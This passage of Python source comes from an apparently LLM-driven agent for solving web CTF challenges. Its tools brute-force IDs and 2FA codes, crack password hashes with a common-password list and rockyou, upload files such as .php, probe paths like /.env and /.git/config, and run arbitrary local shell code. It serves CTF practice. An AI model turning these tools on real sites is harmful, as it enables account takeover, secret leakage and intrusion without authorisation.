            if submit_target:
                btn = _agent_locate(page, submit_target)
                if btn:
                    btn.click(timeout=2000)
                else:
                    el.press("Enter")
            else:
                el.press("Enter")
            page.wait_for_timeout(80)
            body = page.inner_text("body")
        except Exception:
            continue

        m = FLAG_PATTERN.search(body)
        if m:
            return f"FORM_BRUTE_FLAG_FOUND: {m.group(0)} (field={field_target!r}, value={value!r}, after {attempts} attempts)"
        if success_signal and success_signal in body.lower():
            return (f"FORM_BRUTE_SUCCESS: value {value!r} produced the success signal "
                    f"{success_signal!r} after {attempts} attempts. Now navigate to the flag "
                    "page (e.g. '/') to read it — you're past the 2FA gate.")

    return f"brute_force_form: tried all {attempts} value(s), none produced a flag or the success signal."


def _agent_brute_force(page, action):
    """Try a range of values (optionally hashed) against a URL template in
    one shot via direct HTTP requests — reusing the browser's current session
    cookies — instead of burning one LLM turn per guess. Built for exactly
    the IDOR/predictable-ID pattern (e.g. user IDs that are md5(small int)).
    """
    if requests is None:
        return "brute_force needs the 'requests' package, which should already be installed."

    template = action.get("url_template", "")
    if "{value}" not in template:
        return "brute_force requires a url_template containing the literal placeholder {value}."

    explicit_values = action.get("values")
    if explicit_values:
        raw_values = [str(v) for v in explicit_values][:500]
    else:
        start = int(action.get("start", 0))
        end = int(action.get("end", start + 50))
        end = min(end, start + 4000)  # hard cap so one bad instruction can't run forever
        raw_values = [str(i) for i in range(start, end)]

    transform = (action.get("transform") or "plain").lower()

    def apply_transform(v):
        if transform == "md5":
            return hashlib.md5(v.encode()).hexdigest()
        if transform == "sha1":
            return hashlib.sha1(v.encode()).hexdigest()
        if transform == "sha256":
            return hashlib.sha256(v.encode()).hexdigest()
        return v

    try:
        cookies = {c["name"]: c["value"] for c in page.context.cookies()}
    except Exception:
        cookies = {}

    m = re.match(r"^(https?://[^/]+)", page.url)
    origin = m.group(1) if m else ""

    hits = []
    for raw in raw_values:
        val = apply_transform(raw)
        url = template.replace("{value}", val)
        if url.startswith("/"):
            url = origin + url
        try:
            resp = requests.get(url, cookies=cookies, timeout=5)
        except Exception:
            continue
        flag_match = FLAG_PATTERN.search(resp.text)
        if flag_match:
            return f"BRUTE_FORCE_FLAG_FOUND: {flag_match.group(0)} (url={url}, raw_value={raw!r})"
        if "admin" in resp.text.lower() and "admin" not in raw.lower():
            hits.append(f"{url} (raw={raw!r}) -> status {resp.status_code}, mentions 'admin'")

    summary = f"Tried {len(raw_values)} value(s) with transform={transform!r} against the template. "
    summary += ("Interesting hits (no flag yet, may be worth navigating to manually):\n" + "\n".join(hits[:10])
                if hits else "No flag pattern found in any response.")
    return summary


def _agent_decode_text(action):
    """Deterministically decode a piece of text the agent flagged as
    scrambled/encoded — ROT13, base64, hex, or URL-encoding. Models are
    genuinely error-prone doing letter-by-letter cipher math in their head,
    especially on longer strings, so this guarantees a correct decode instead
    of leaving it to chance.
    """
    text = action.get("text", "")
    if not text:
        return "decode_text requires 'text' (the scrambled string to decode)."
    encoding = (action.get("encoding") or "rot13").lower()

    try:
        if encoding == "rot13":
            decoded = codecs.encode(text, "rot_13")
        elif encoding == "base64":
            padded = text.strip()
            padded += "=" * (-len(padded) % 4)
            decoded = base64.b64decode(padded).decode("utf-8", errors="replace")
        elif encoding == "hex":
            cleaned = re.sub(r"[^0-9a-fA-F]", "", text)
            decoded = bytes.fromhex(cleaned).decode("utf-8", errors="replace")
        elif encoding == "url":
            import urllib.parse
            decoded = urllib.parse.unquote(text)
        else:
            return f"Unknown encoding {encoding!r} — use rot13, base64, hex, or url."
    except Exception as e:
        return f"Could not decode as {encoding}: {e}"

    return f"DECODED ({encoding}): {decoded!r}"


COMMON_PASSWORDS = [
    "password", "123456", "123456789", "12345678", "12345", "qwerty", "abc123",
    "password1", "password123", "admin", "admin123", "root", "toor", "letmein",
    "welcome", "monkey", "dragon", "master", "superman", "iloveyou", "sunshine",
    "princess", "football", "charlie", "aa123456", "donald", "qwerty123", "1q2w3e4r",
    "apple@123", "apple123", "Password1", "P@ssw0rd", "changeme", "secret",
    "administrator", "test", "test123", "guest", "flag", "picoctf", "ctf",
    "iamadmin", "adminadmin", "pass123", "1234567890", "qwertyuiop", "1qaz2wsx",
]

# Wordlist search order: a bundled common list (instant, no file needed), then
# optional local wordlist files if the user has them (rockyou is the CTF
# standard — most kali/security setups have it).
_WORDLIST_PATHS = [
    "rockyou.txt", "/usr/share/wordlists/rockyou.txt",
    os.path.expanduser("~/rockyou.txt"), "/opt/rockyou.txt",
]


def _hash_fn_for(algo):
    return {"md5": hashlib.md5, "sha1": hashlib.sha1, "sha256": hashlib.sha256,
            "sha512": hashlib.sha512}.get(algo.lower())


def crack_password_hash(target_hash, algos=("sha256", "md5", "sha1", "sha512"), max_words=5_000_000):
    """Crack a password hash by dictionary attack against a real wordlist —
    the correct way to reverse a password hash (you canNOT compute it in your
    head, and it's not a small integer). Tries a bundled common-password list
    first, then rockyou.txt if available locally. Returns (password, algo) or
    (None, None).
    """
    target_hash = target_hash.strip().lower()

    # 1) bundled common list — instant, catches the easy ones
    for algo in algos:
        fn = _hash_fn_for(algo)
        if not fn:
            continue
        for pw in COMMON_PASSWORDS:
            if fn(pw.encode()).hexdigest() == target_hash:
                return pw, algo

    # 2) local wordlist file if present
    wordlist = next((p for p in _WORDLIST_PATHS if os.path.exists(p)), None)
    if wordlist:
        fns = [(_hash_fn_for(a), a) for a in algos if _hash_fn_for(a)]
        try:
            with open(wordlist, "r", encoding="latin-1") as f:
                for i, line in enumerate(f):
                    if i >= max_words:
                        break
                    pw = line.rstrip("\n")
                    for fn, algo in fns:
                        if fn(pw.encode()).hexdigest() == target_hash:
                            return pw, algo
        except Exception:
            pass

    return None, None


def _agent_crack_password_hash(action):
    target = action.get("target_hash", "")
    if not target:
        return "crack_password_hash requires 'target_hash' (the hash string to crack)."
    algos = action.get("algos") or ("sha256", "md5", "sha1", "sha512")
    pw, algo = crack_password_hash(target, algos=algos)
    if pw:
        return f"PASSWORD_CRACKED: the {algo} hash {target[:16]}... is the password {pw!r}. Use this exact password to log in."
    return (f"crack_password_hash: could not crack {target[:16]}... against the built-in common list"
            + (" or the local rockyou wordlist" if any(os.path.exists(p) for p in _WORDLIST_PATHS) else
               " (no rockyou.txt wordlist found locally — for tougher hashes, download rockyou.txt "
               "into the app folder and try again)")
            + ". The password may be uncommon.")


def _agent_crack_hash(action):
    """Given a hash the agent already observed (e.g. its own account's ID
    in a URL after logging in) and a guessed transform, search a range of
    plain values to find what actually produces it — this is how the agent
    discovers the real numbering scheme/offset itself (e.g. 'oh, my own
    account is id 3000, so ids aren't small sequential numbers starting at
    0') instead of a person having to work that out and hint it in advance.
    Pure local computation, no network call, so a wide range is still fast.
    """
    target_hash = (action.get("target_hash") or "").strip().lower()
    if not target_hash:
        return "crack_hash requires target_hash (the hash string you already observed)."

    transform = (action.get("transform") or "md5").lower()
    hash_fn = {"md5": hashlib.md5, "sha1": hashlib.sha1, "sha256": hashlib.sha256}.get(transform)
    if not hash_fn:
        return f"Unknown transform {transform!r} — use md5, sha1, or sha256."

    start = int(action.get("start", 0))
    end = int(action.get("end", start + 5000))
    end = min(end, start + 200000)  # still instant even at this size, pure local compute

    for i in range(start, end):
        if hash_fn(str(i).encode()).hexdigest() == target_hash:
            return f"CRACKED: {target_hash} = {transform}({i!r}) — the ID scheme uses plain integers, this account's underlying id is {i}."

    return (f"Could not crack {target_hash} as {transform}(integer) in range [{start}, {end}). "
            "Try a wider range, or the underlying value might not be a plain integer "
            "(could be an email, username, or integer-with-prefix — try those as target_hash inputs conceptually).")


def _agent_upload_file(page, action):
    """Perform a REAL browser file upload via Playwright's native
    set_input_files, instead of the fragile 'construct a File/DataTransfer
    object in JS and assign it to input.files' trick. That JS approach often
    fails silently — it can skip the change/input event the page's own
    validation or submit handler is listening for, so the form never
    actually POSTs anything even though the JS call itself reports success.
    set_input_files is Playwright's built-in mechanism for this and fires
    the events a real user's file picker would.

    Writes the given text content to a temp file with the requested
    filename, points the located <input type=file> at it, optionally clicks
    a submit button, and reports what happened plus a snippet of the
    resulting page so the agent can see where the upload landed.
    """
    field_target = action.get("field_target", "")
    filename = action.get("filename") or "upload.txt"
    content = action.get("content", "")
    submit_target = action.get("submit_target", "")

    if not field_target:
        return "upload_file requires 'field_target' (the file input's name/id/CSS selector)."
    if not content:
        return "upload_file requires 'content' (the exact text content of the file to upload)."

    # Sanitize the filename component only — keep the extension the agent
    # chose (e.g. .php), since that's usually the whole point of the upload.
    safe_name = re.sub(r'[\\/*?:"<>|]', "_", filename) or "upload.txt"

    tmp_dir = tempfile.mkdtemp(prefix="ctf_upload_")
    tmp_path = os.path.join(tmp_dir, safe_name)
    try:
        with open(tmp_path, "w", encoding="utf-8") as f:
            f.write(content)
    except Exception as e:
        return f"upload_file: could not write temp file — {e}"

    el = _locate_input_field(page, field_target)
    if el is None:
        # file inputs are frequently hidden/styled-over by a custom button,
        # so also try a direct CSS match for input[type=file] as a fallback
        try:
            loc = page.locator("input[type='file']")
            if loc.count() > 0:
                el = loc.first
        except Exception:
            pass
    if el is None:
        return f"upload_file: could not find a file input matching {field_target!r} (or any input[type='file'] on the page)."

    try:
        el.set_input_files(tmp_path, timeout=5000)
    except Exception as e:
        return f"upload_file: set_input_files failed — {e}"

    if submit_target:
        btn = _agent_locate(page, submit_target)
        if btn:
            try:
                btn.click(timeout=3000)
            except Exception as e:
                return f"upload_file: file was selected but clicking submit_target failed — {e}. Try a different submit_target or click action."
        else:
            return (f"upload_file: file {safe_name!r} was selected in the input, but could not find "
                    f"a submit button matching {submit_target!r} — the file is chosen but NOT yet submitted. "
                    "Use a click action on the actual submit button next.")

    try:
        page.wait_for_timeout(700)
        body = page.inner_text("body")
    except Exception:
        body = ""

    flag_match = FLAG_PATTERN.search(body)
    if flag_match:
        return f"UPLOAD_FLAG_FOUND: {flag_match.group(0)} (uploaded {safe_name!r} to field {field_target!r})"

    snippet = body[:800] if body else "(page had no readable text after upload)"
    return (f"upload_file: uploaded {safe_name!r} to field {field_target!r}"
            + (f" and clicked {submit_target!r}" if submit_target else "")
            + f". Resulting page text (check here for the actual stored filename/path — "
            f"servers often rename uploads rather than keeping your exact filename):\n{snippet}")


def _agent_fetch_url(page, action):
    """Directly fetch a URL's raw content server-side (reusing the browser's
    current session cookies for auth) instead of relying on browser
    JavaScript to read it. This exists because JS fetch chains are an easy
    place for the agent to make an invisible mistake: writing
    `fetch(url).then(r => r.text()).then(t => console.log(t))` DOES fetch
    the content successfully, but run_js only ever sees the final RESOLVED
    VALUE of the expression — and since console.log() returns undefined,
    the agent gets back "JS result: undefined" even though the fetch worked
    perfectly. It looks like a dead end when it isn't one.

    This also reliably handles binary responses (heap dumps, backups,
    pcaps, DB files) that don't render as visible page text at all: if the
    content isn't valid UTF-8 text, it extracts printable ASCII runs (like
    the `strings` command) and searches those for the flag, since flags
    embedded in binary dumps are still stored as plain ASCII substrings.
    """
    url = action.get("url", "")
    if not url:
        return "fetch_url requires 'url' (absolute, or relative to the current site)."
    if requests is None:
        return "fetch_url needs the 'requests' package, which should already be installed."

    try:
        cookies = {c["name"]: c["value"] for c in page.context.cookies()}
    except Exception:
        cookies = {}

    if not url.startswith(("http://", "https://")):
        m = re.match(r"^(https?://[^/]+)", page.url)
        origin = m.group(1) if m else ""
        url = origin + (url if url.startswith("/") else "/" + url)

    try:
        resp = requests.get(url, cookies=cookies, timeout=25,
                             headers={"User-Agent": "Mozilla/5.0 (CTF-assistant)"})
    except Exception as e:
        return f"fetch_url: request failed — {e}"

    raw = resp.content
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError:
        text = None

    if text is not None:
        m = FLAG_PATTERN.search(text)
        if m:
            return f"FETCH_FLAG_FOUND: {m.group(0)} (url={url}, status={resp.status_code})"
        return (f"fetch_url: {url} -> status {resp.status_code}, {len(raw)} bytes (text). "
                f"No flag pattern found. Snippet:\n{text[:1000]}")

    # Binary content — extract printable ASCII runs (equivalent to `strings`)
    # and search those, since a flag inside a binary dump still appears as
    # a plain readable substring even though the file as a whole isn't text.
    strings_found = re.findall(rb"[\x20-\x7e]{6,}", raw)
    strings_text = b"\n".join(strings_found).decode("ascii", errors="replace")
    m = FLAG_PATTERN.search(strings_text)
    if m:
        return (f"FETCH_FLAG_FOUND: {m.group(0)} (url={url}, status={resp.status_code}, "
                 "found via strings-extraction on binary content)")

    sample = [s.decode("ascii", errors="replace") for s in strings_found[:15]]
    return (f"fetch_url: {url} -> status {resp.status_code}, {len(raw)} bytes (binary). "
            f"Extracted {len(strings_found)} printable strings, no flag pattern among them. "
            f"Sample strings: {sample}")


def _agent_run_command(page, action):
    """Execute arbitrary Python or bash LOCALLY (on the user's own machine,
    the same machine running this app) and return its output. This is the
    escape hatch for anything the other structured actions don't cover —
    a custom multi-step exploit script (e.g. requests-based auth chains,
    raw socket code for a service the browser can't reach), local CLI tools
    if installed (sqlmap, hashcat, john, openssl, nc), or any computation
    that's easier to just write code for than to force into one of the
    fixed action shapes. This mirrors what a real pentester's terminal
    lets them do, and closes the gap between "pick from a menu of presets"
    and genuine on-the-fly scripting.

    The current page's URL and cookies are made available to the script via
    environment variables (CTF_URL, CTF_COOKIES as a JSON string) so a
    Python requests-based script can carry the same session without the
    agent having to hardcode it.
    """
    command = action.get("command", "")
    language = (action.get("language") or "python").lower()
    timeout_seconds = min(int(action.get("timeout_seconds", 30)), 60)

    if not command:
        return "run_command requires 'command' (the Python or bash code to execute locally)."

    try:
        cookies = {c["name"]: c["value"] for c in page.context.cookies()}
    except Exception:
        cookies = {}
    env = os.environ.copy()
    env["CTF_URL"] = page.url
    env["CTF_COOKIES"] = json.dumps(cookies)

    suffix = ".py" if language == "python" else ".sh"
    tmp_dir = tempfile.mkdtemp(prefix="ctf_cmd_")
    tmp_path = os.path.join(tmp_dir, f"script{suffix}")
    try:
        with open(tmp_path, "w", encoding="utf-8") as f:
            f.write(command)
    except Exception as e:
        return f"run_command: could not write script file — {e}"

    interpreter = [sys.executable] if language == "python" else ["bash"]
    try:
        result = subprocess.run(
            interpreter + [tmp_path], capture_output=True, text=True,
            timeout=timeout_seconds, env=env, cwd=tmp_dir,
        )
    except subprocess.TimeoutExpired:
        return f"run_command: script timed out after {timeout_seconds}s. Simplify it or raise timeout_seconds (max 60)."
    except Exception as e:
        return f"run_command: execution failed — {e}"

    output = (result.stdout or "") + (("\nSTDERR:\n" + result.stderr) if result.stderr else "")
    flag_match = FLAG_PATTERN.search(output)
    if flag_match:
        return f"COMMAND_FLAG_FOUND: {flag_match.group(0)} (from script output)"

    output = output[:3000]
    return f"run_command: exit code {result.returncode}. Output:\n{output}" if output else \
           f"run_command: exit code {result.returncode}, no output produced."


def _agent_execute_action(page, action):
    kind = action.get("action")
    try:
        if kind == "test_ssti":
            return _agent_test_ssti(page, action)
        elif kind == "upload_file":
            return _agent_upload_file(page, action)
        elif kind == "fetch_url":
            return _agent_fetch_url(page, action)
        elif kind == "run_command":
            return _agent_run_command(page, action)
        elif kind == "run_js":
            code = action.get("code", "")
            if not code:
                return "run_js requires 'code' (a JS expression or function to evaluate)."
            try:
                result = page.evaluate(code)
                result_str = json.dumps(result) if result is not None else "undefined"
            except Exception as e:
                return f"JS execution error: {e}"
            flag_match = FLAG_PATTERN.search(result_str)
            if flag_match:
                return f"JS_FLAG_FOUND: {flag_match.group(0)} (from running: {code!r} -> {result_str})"
            return f"JS result: {result_str}"
        elif kind == "decode_text":
            return _agent_decode_text(action)
        elif kind == "crack_password_hash":
            return _agent_crack_password_hash(action)
        elif kind == "crack_hash":
            return _agent_crack_hash(action)
        elif kind == "navigate":
            page.goto(action["url"], timeout=15000)
            return "Navigated OK."
        elif kind == "click":
            el = _agent_locate(page, action.get("target", ""))
            if el is None:
                return "Could not find an element matching that target."
            el.click(timeout=3000)
            return "Clicked."
        elif kind == "fill":
            el = _agent_locate(page, action.get("target", ""))
            if el is None:
                return "Could not find an element matching that target."
            el.fill(action.get("value", ""), timeout=3000)
            return "Filled."
        elif kind == "set_cookie":
            page.context.add_cookies([{"name": action["name"], "value": action["value"], "url": page.url}])
            return "Cookie set."
        elif kind == "wait":
            page.wait_for_timeout(int(action.get("ms", 1000)))
            return "Waited."
        elif kind == "brute_force":
            return _agent_brute_force(page, action)
        elif kind == "brute_force_form":
            return _agent_brute_force_form(page, action)
        else:
            return f"Unknown action type: {kind!r}"
    except Exception as e:
        return f"Action error: {e}"


def _extract_json_objects(text):
    """Scan for every balanced-brace {...} substring (proper depth tracking,
    not a naive 'first { to last }' regex) and return the ones that parse as
    valid JSON, in the order they appear. Correctly handles nested objects
    (e.g. {"action": ..., "headers": {...}}) and cases where the model wrote
    more than one JSON block in the same reply (e.g. it second-guessed itself
    mid-response) without letting a later broken/truncated block corrupt an
    earlier valid one.
    """
    results = []
    depth = 0
    start = None
    for i, ch in enumerate(text):
        if ch == "{":
            if depth == 0:
                start = i
            depth += 1
        elif ch == "}":
            if depth > 0:
                depth -= 1
                if depth == 0 and start is not None:
                    candidate = text[start:i + 1]
                    try:
                        results.append(json.loads(candidate))
                    except Exception:
                        pass
                    start = None
    return results


def _parse_agent_json(text):
    text = text.strip()
    objects = _extract_json_objects(text)
    if not objects:
        return None
    # Prefer the LAST valid object that actually has an "action" key — if the
    # model second-guessed itself mid-reply, the later block is its final
    # answer; if that later block got truncated/invalid, this naturally falls
    # back to the last one that DID parse successfully.
    for obj in reversed(objects):
        if isinstance(obj, dict) and "action" in obj:
            return obj
    return None


def _ask_agent_for_action(client, model_id, system_prompt, user_msg, log, step_label, max_retries=1):
    """Call Claude for the next action; if the reply can't be parsed as the
    expected JSON (e.g. it added a sentence of reasoning first and got cut
    off), retry once with an extra reminder instead of aborting the whole
    run over a single bad reply. Returns (action_dict_or_None, raw_reply).
    """
    reminder = "\n\nReminder: reply with ONLY the JSON object, nothing else — your entire reply must start with { and end with }."
    attempt_msg = user_msg
    raw_reply = ""
    for attempt in range(max_retries + 1):
        try:
            response = client.messages.create(
                model=model_id,
                max_tokens=1500,
                system=system_prompt,
                messages=[{"role": "user", "content": attempt_msg}],
            )
            raw_reply = "".join(b.text for b in response.content if b.type == "text").strip()
        except Exception as e:
            log.append(f"{step_label}: Claude API error — {e}")
            return None, raw_reply
        action = _parse_agent_json(raw_reply)
        if action and "action" in action:
            return action, raw_reply
        log.append(f"{step_label}: attempt {attempt + 1} — could not parse action from reply: {raw_reply[:200]!r}")
        attempt_msg = user_msg + reminder
    return None, raw_reply


def agentic_web_solve(url, challenge_description, client, model_id, time_budget_seconds=170, max_steps=35):
    """General-purpose web CTF agent: repeatedly reads the page state, asks
    Claude to decide the single next action (register, login, click, fill,
    inspect/set a cookie...), executes it in a real browser, and repeats —
    for challenges too open-ended for a fixed script. Returns (flag, log_lines).
    """
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    log = []
    flag = None
    history = []
    notes = []
    start = time.time()

    with sync_playwright() as p:
        browser = None
        page = None
        launch_error = None
        for launch_attempt in range(2):
            try:
                browser = p.chromium.launch(headless=False)
                page = browser.new_page()
                page.goto(url, timeout=20000)
                page.wait_for_timeout(1000)
                launch_error = None
                break
            except Exception as e:
                launch_error = e
                log.append(f"Browser launch/connect attempt {launch_attempt + 1}/2 failed: {e}")
                try:
                    if browser:
                        browser.close()
                except Exception:
                    pass
                browser = None
                page = None
                time.sleep(2)

        if launch_error is not None or page is None:
            log.append(
                f"Could not connect to {url} after 2 attempts — the challenge instance may be "
                f"offline, restarted, or the port changed. Last error: {launch_error}"
            )
            return None, log

        try:
            for step in range(max_steps):
                if time.time() - start > time_budget_seconds:
                    log.append(f"Time budget ({time_budget_seconds}s) reached — stopping.")
                    break

                state = _agent_get_page_state(page)
                m = FLAG_PATTERN.search(state["visible_text"])
                if m:
                    flag = m.group(0)
                    log.append(f"Step {step}: flag spotted directly in page text.")
                    break

                user_msg = json.dumps({
                    "challenge_description": challenge_description,
                    "current_state": state,
                    "notes_so_far": notes,
                    "recent_history": history[-8:],
                }, indent=2)[:7000]

                action, raw_reply = _ask_agent_for_action(
                    client, model_id, AGENT_SYSTEM_PROMPT, user_msg, log, f"Step {step}")
                if not action:
                    log.append(f"Step {step}: giving up after retry — stopping.")
                    break

                log.append(f"Step {step}: decided action = {action}")
                if action.get("note"):
                    notes.append(f"[step {step}] {action['note']}")

                if action["action"] == "done":
                    candidate = action.get("flag", "")
                    m2 = FLAG_PATTERN.search(candidate) or FLAG_PATTERN.search(state["visible_text"])
                    if m2:
                        flag = m2.group(0)
                        log.append(f"Step {step}: agent reports done, flag verified against pattern.")
                        break
                    else:
                        log.append(
                            f"Step {step}: agent claimed done with {candidate!r}, but that is not a "
                            "real flag{...} pattern anywhere in the claim or the page — rejecting this "
                            "as a false success and continuing."
                        )
                        history.append({"action": action, "result": "Rejected: not a real flag, keep looking."})
                        page.wait_for_timeout(500)
                        continue
                if action["action"] == "give_up":
                    log.append(f"Step {step}: agent gave up — {action.get('reason', '')}")
                    break

                result = _agent_execute_action(page, action)
                log.append(f"Step {step}: result = {result}")
                if result.startswith(("BRUTE_FORCE_FLAG_FOUND: ", "JS_FLAG_FOUND: ", "SSTI_FLAG_FOUND: ", "FORM_BRUTE_FLAG_FOUND: ", "UPLOAD_FLAG_FOUND: ", "FETCH_FLAG_FOUND: ", "COMMAND_FLAG_FOUND: ")):
                    flag_match = FLAG_PATTERN.search(result)
                    if flag_match:
                        flag = flag_match.group(0)
                        log.append(f"Step {step}: flag recovered from action result.")
                        break
                history.append({"action": action, "result": result})
                page.wait_for_timeout(500)

            if flag:
                page.wait_for_timeout(1000)
        finally:
            browser.close()

    return flag, log


def netcat_auto_solve(host, port, client, model_id, time_budget_seconds=150, max_turns=40):
    """Connect to a raw TCP interactive-fiction challenge, read what it
    prints, ask Claude to decide the correct response (the game hinges on
    spotting subtly-wrong AI claims/code/citations), send that back, and
    repeat until a flag appears, the connection closes, or the time/turn
    budget runs out.

    Returns (flag_or_None, transcript_log_lines).
    """
    flag_pattern = FLAG_PATTERN
    log = []
    flag = None
    start = time.time()

    def read_until_quiet(sock, quiet_seconds=1.2, max_wait=10):
        buf = b""
        last_data_time = time.time()
        deadline = time.time() + max_wait
        sock.settimeout(0.3)
        while time.time() < deadline:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    return buf, True  # connection closed
                buf += chunk
                last_data_time = time.time()
            except socket.timeout:
                if buf and (time.time() - last_data_time) >= quiet_seconds:
                    break
                continue
        return buf, False

    def connect_with_hard_timeout(host, port, timeout=15):
        # socket.create_connection() doesn't actually bound the DNS lookup
        # step with `timeout` on all platforms — if that hangs (flaky DNS,
        # a firewall silently dropping the raw TCP port), the whole app can
        # appear frozen forever. Running it in a daemon thread with a hard
        # wall-clock deadline guarantees we always come back with either a
        # socket or a clear error, even if the lookup itself never returns.
        result_q = queue.Queue()

        def worker():
            try:
                s = socket.create_connection((host, port), timeout=timeout)
                result_q.put(("ok", s))
            except Exception as e:
                result_q.put(("err", e))

        t = threading.Thread(target=worker, daemon=True)
        t.start()
        try:
            status, payload = result_q.get(timeout=timeout + 5)
        except queue.Empty:
            raise TimeoutError(
                f"Connection to {host}:{port} timed out after {timeout + 5}s. "
                "This usually means the network is blocking raw TCP on this port "
                "(common on shared/venue Wi-Fi even when normal web browsing works) "
                "or the hostname isn't resolving. Try a different network (e.g. a "
                "phone hotspot) or test manually in Terminal with: "
                f"nc {host} {port}"
            )
        if status == "err":
            raise payload
        return payload

    try:
        sock = connect_with_hard_timeout(host, port, timeout=15)
    except Exception as e:
        return None, [f"Could not connect to {host}:{port} — {e}"]

    try:
        turn = 0
        while time.time() - start < time_budget_seconds and turn < max_turns:
            turn += 1
            chunk, closed = read_until_quiet(sock)
            if not chunk:
                log.append(f"Turn {turn}: no data received — stopping.")
                break

            text = chunk.decode(errors="replace")
            log.append(f"Turn {turn} received:\n{text.strip()}")

            m = flag_pattern.search(text)
            if m:
                flag = m.group(0)
                log.append(f"Turn {turn}: flag found.")
                break

            if closed:
                log.append(f"Turn {turn}: connection closed by server after this message.")
                break

            try:
                response = client.messages.create(
                    model=model_id,
                    max_tokens=1500,
                    system=NETCAT_SYSTEM_PROMPT,
                    messages=[{"role": "user", "content": text}],
                )
                reply = "".join(b.text for b in response.content if b.type == "text").strip()
                reply = reply.strip("`\"' \n")
            except Exception as e:
                log.append(f"Turn {turn}: Claude API error — {e}")
                break

            log.append(f"Turn {turn}: sending → {reply!r}")
            try:
                sock.sendall((reply + "\n").encode())
            except Exception as e:
                log.append(f"Turn {turn}: send failed — {e}")
                break
    finally:
        try:
            sock.close()
        except Exception:
            pass

    return flag, log


COMMON_CTF_PATHS = [
    # Spring Boot Actuator — extremely common misconfiguration in these challenges
    "/actuator", "/actuator/heapdump", "/actuator/env", "/actuator/health",
    "/actuator/info", "/actuator/mappings", "/actuator/beans",
    "/actuator/configprops", "/actuator/loggers", "/actuator/httptrace",
    "/actuator/metrics", "/actuator/threaddump", "/actuator/shutdown",
    # Source control / config leaks
    "/.git/config", "/.git/HEAD", "/.env", "/.env.local", "/config.php.bak",
    "/web.config", "/.DS_Store", "/.htaccess",
    # API docs — often signposted exactly like this challenge's "API Documentation" article
    "/swagger-ui.html", "/swagger-ui/", "/v2/api-docs", "/v3/api-docs",
    "/api-docs", "/api/swagger.json", "/openapi.json", "/graphql",
    # Generic recon
    "/robots.txt", "/sitemap.xml", "/.well-known/security.txt",
    "/backup.zip", "/backup.sql", "/db.sql", "/dump.sql",
    "/admin", "/console", "/debug", "/phpinfo.php", "/server-status",
    "/flag", "/flag.txt", "/FLAG", "/flag.php",
]


def probe_common_paths(base_url, timeout=4, max_workers=12):
    """Fast recon pre-pass: hit a curated list of common CTF/misconfiguration
    paths in parallel (actuator endpoints, leaked .git/.env, swagger docs,
    backups, etc.) BEFORE spending expensive step-by-step agent turns
    guessing paths one at a time. Runs in a few seconds total.

    Returns (flag_or_None, findings_text) — findings_text lists every
    non-404 path found (status code + a content snippet) so the agent can
    prioritize investigating those instead of guessing blind.
    """
    if requests is None:
        return None, ""
    m = re.match(r"^(https?://[^/]+)", base_url)
    origin = m.group(1) if m else base_url.rstrip("/")

    findings = []
    flag_found = {"flag": None}

    def check(path):
        if flag_found["flag"]:
            return None
        url = origin + path
        try:
            resp = requests.get(url, timeout=timeout, allow_redirects=True,
                                 headers={"User-Agent": "Mozilla/5.0 (CTF-assistant)"})
        except Exception:
            return None
        if resp.status_code == 404:
            return None
        text_snippet = ""
        try:
            content_type = resp.headers.get("content-type", "")
            if "image" not in content_type and "octet-stream" not in content_type:
                body = resp.text[:500]
                text_snippet = body
                m2 = FLAG_PATTERN.search(resp.text)
                if m2:
                    flag_found["flag"] = m2.group(0)
                    return f"{path} -> {resp.status_code} *** FLAG FOUND: {m2.group(0)} ***"
        except Exception:
            pass
        return f"{path} -> {resp.status_code}" + (f" | {text_snippet[:150]!r}" if text_snippet else "")

    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        futures = {executor.submit(check, p): p for p in COMMON_CTF_PATHS}
        for future in as_completed(futures):
            if flag_found["flag"]:
                break
            result = future.result()
            if result:
                findings.append(result)

    findings_text = "\n".join(findings) if findings else "(no interesting non-404 paths found in the common-path sweep)"
    return flag_found["flag"], findings_text


def _extract_target_threshold(text, default=75):
    """Read a 'Target accuracy: NN%' style label if present, so the sweep
    threshold isn't hardcoded to one specific challenge's number."""
    m = re.search(r"target\s*(?:accuracy)?\s*[:\-]?\s*(\d{1,3}(?:\.\d+)?)\s?%", text, re.IGNORECASE)
    if m:
        try:
            return float(m.group(1))
        except Exception:
            pass
    return default


def smart_web_solve(url, challenge_description, client, model_id, time_budget_seconds=175, max_steps=35):
    """One entry point that figures out what KIND of web challenge it's
    looking at and handles it accordingly, instead of the person having to
    pick a specific mode:
      - a click-to-train / tune-a-parameter challenge -> the learning-rate sweep
      - anything else (register/login, hidden paths, session/cookie games,
        static pages needing 'dev tools' style digging) -> the general agent,
        fed extra recon (HTML comments, hinted paths, console, network).
    Returns (flag_or_None, log_lines).
    """
    if not url.startswith(("http://", "https://")):
        url = "http://" + url

    log = []
    flag = None
    console_log = []
    network_log = []
    network_flag_holder = {"flag": None}  # set by the response listener if a flag shows up in ANY response body
    start = time.time()

    # Fast recon pre-pass, before spending any expensive agent turns: sweep
    # known CTF/misconfiguration paths in parallel. Either finds the flag
    # outright (common for challenges like "an endpoint exposes a memory
    # dump" -> Spring Actuator /actuator/heapdump), or at minimum gives the
    # agent a prioritized list of real, non-404 paths instead of guessing.
    probe_flag, probe_findings = probe_common_paths(url)
    log.append("Common-path recon sweep:\n" + probe_findings)
    if probe_flag:
        log.append("Flag found directly in the common-path sweep — no browser agent needed.")
        return probe_flag, log

    def on_response(resp):
        try:
            network_log.append(f"{resp.request.method} {resp.url} -> {resp.status}")
        except Exception:
            pass
        if network_flag_holder["flag"]:
            return  # already found one, no need to keep scanning bodies
        try:
            content_type = resp.headers.get("content-type", "")
            if content_type and "image" not in content_type and "font" not in content_type:
                body = resp.text()
                m = FLAG_PATTERN.search(body)
                if m:
                    network_flag_holder["flag"] = m.group(0)
        except Exception:
            pass  # some responses (redirects, opaque, etc.) can't be read as text — fine to skip

    with sync_playwright() as p:
        browser = None
        page = None
        launch_error = None
        # A flaky launch/connect (common cause: the picoCTF instance died,
        # or a transient browser crash) shouldn't burn a whole self-correcting
        # attempt on nothing — the earlier diagnosis-LLM call literally had
        # nothing useful to say when this happened ("the log is empty").
        # Retry just the launch+connect step once, cheaply, before falling
        # back to the outer retry logic.
        for launch_attempt in range(2):
            try:
                browser = p.chromium.launch(headless=False)
                page = browser.new_page()
                page.on("console", lambda msg: console_log.append(f"[{msg.type}] {msg.text}"))
                page.on("response", on_response)
                page.goto(url, timeout=20000)
